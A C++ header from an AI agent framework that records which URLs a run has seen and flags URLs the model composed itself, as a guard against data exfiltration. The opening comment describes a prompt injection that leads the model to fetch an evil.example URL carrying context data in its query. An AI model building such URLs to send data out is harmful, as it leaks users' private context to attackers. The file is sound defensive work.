// =============================================================================
// src/core/url_provenance.h — which URLs a run has seen, and whether one was composed (7.34)
// =============================================================================
// web_fetch is Effect::None, so no gate ever looked at it — and a URL is a
// channel: a prompt injection that makes the model fetch
// https://evil.example/?d=<something from the context> has sent that data out
// with a GET. What matters is not who supplied the URL but whether the MODEL
// COMPOSED it. A URL copied verbatim from something the run saw (the person's
// message, a search result, a fetched page, an email, a memory) cannot carry
// data its source's author did not already have; one that appears nowhere
// verbatim was built by the model, and building is the only way to smuggle
// context out. Legitimate composed fetches exist (https://wttr.in/Buenos+Aires),
// which is why 7.34 first *observes* (FUNES_FETCH_GATE=log, fetch_gate.h).
//
// Pure functions and a value type; no I/O. Normalization keeps what matters
// to the server (path and query exactly) and drops what does not (scheme/host
// case, a default port, a fragment, a trailing slash).
// =============================================================================

#pragma once
#include <cstddef>
#include <cstdint>
#include <map>
#include <string>
#include <vector>

namespace funes::urls {

// "https://Example.com:443/a/?q=1#frag" → "https://example.com/a?q=1". "" for
// anything that is not an http(s) URL with a host. Userinfo is kept (it can
// carry data), the query is kept byte for byte.
std::string normalize(const std::string& url);

// The lowercase host of a normalized or raw URL, without userinfo, port and a
// leading "www." ("" when there is none).
std::string host_of(const std::string& url);

// The http(s) URLs written in a text, raw (not normalized), in order, without
// the punctuation that ends a sentence or closes a markdown link; at most
// `cap` of them. Case-insensitive on the scheme.
std::vector<std::string> extract(const std::string& text, size_t cap = 500);

// Where a URL was seen. Declaration order is the order a class is reported
// in when several apply (the most trustworthy first).
enum class Source { Person = 0, Memory, Search, Page, Tool, MemoryTainted };
const char* source_name(Source s);   // "person" "memory" "search" "page" "tool" "memory_tainted"

struct Classification {
    bool        valid = false;       // an http(s) URL at all
    bool        seen = false;        // verbatim in something the run saw
    std::string source;              // seen: the first source_name() that had it
    bool        same_host = false;   // composed: the host was seen somewhere
    std::string host;                // "evil.example"
    bool        has_query = false;
    size_t      query_len = 0;       // bytes after '?', before '#'
    // "seen:person" | "seen:search" | ... | "composed:same_host" |
    // "composed:new_host" | "invalid"
    std::string label() const;
    bool composed() const { return valid && !seen; }
};

class UrlProvenance {
public:
    // Every URL in `text`, as seen from `source`. A run keeps at most
    // kMaxUrls; one past that is dropped (the run then reads as "composed",
    // the safe side).
    void note_text(const std::string& text, Source source);

    Classification classify(const std::string& url) const;

    size_t size() const { return full_.size(); }
    static constexpr size_t kMaxUrls = 20000;

private:
    void note_url(const std::string& raw, Source source);
    std::map<std::string, uint8_t> full_;    // normalized URL → bitmask of Source
    std::map<std::string, uint8_t> bare_;    // the same without its query (only for URLs that had one)
    std::map<std::string, uint8_t> hosts_;
};

} // namespace funes::urls
